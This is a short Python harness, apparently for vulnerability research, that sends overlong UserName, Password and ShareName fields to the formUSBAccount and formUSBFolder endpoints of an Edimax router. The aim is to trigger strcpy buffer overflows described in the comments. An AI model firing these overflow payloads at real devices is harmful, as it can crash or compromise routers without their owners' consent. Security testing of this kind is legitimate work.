import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-usb-probe.json'
cases = []
# formUSBAccount: addFolder non-empty reaches strcpy(v15, UserName)
for n in (32, 64, 96, 128, 256):
    cases.append({
        'name': f'formUSBAccount_addFolder_UserName_{n}',
        'path': '/goform/formUSBAccount',
        'body': f'addFolder=1&Share=ON&Required=ON&UserName={"A"*n}&Password=pw&USBReadWrite=1',
        'markers': [],
    })
cases.append({'name':'formUSBAccount_addFolder_UserName_normal','path':'/goform/formUSBAccount','body':'addFolder=1&Share=ON&Required=ON&UserName=user1&Password=pw&USBReadWrite=1','markers':[]})
# formUSBAccount: Password long
for n in (32, 64, 128, 256):
    cases.append({
        'name': f'formUSBAccount_addFolder_Password_{n}',
        'path': '/goform/formUSBAccount',
        'body': f'addFolder=1&Share=ON&Required=ON&UserName=user1&Password={"A"*n}&USBReadWrite=1',
        'markers': [],
    })
# formUSBFolder: addFolder non-empty reaches strcpy(&v19[17], ShareName)
for n in (32, 64, 96, 128, 256):
    cases.append({
        'name': f'formUSBFolder_addFolder_ShareName_{n}',
        'path': '/goform/formUSBFolder',
        'body': f'addFolder=1&AllF=ON&ShareName={"A"*n}&SelectName=share&configNum=0',
        'markers': [],
    })
cases.append({'name':'formUSBFolder_addFolder_ShareName_normal','path':'/goform/formUSBFolder','body':'addFolder=1&AllF=ON&ShareName=share1&SelectName=share&configNum=0','markers':[]})
p.CASES = cases
p.main()
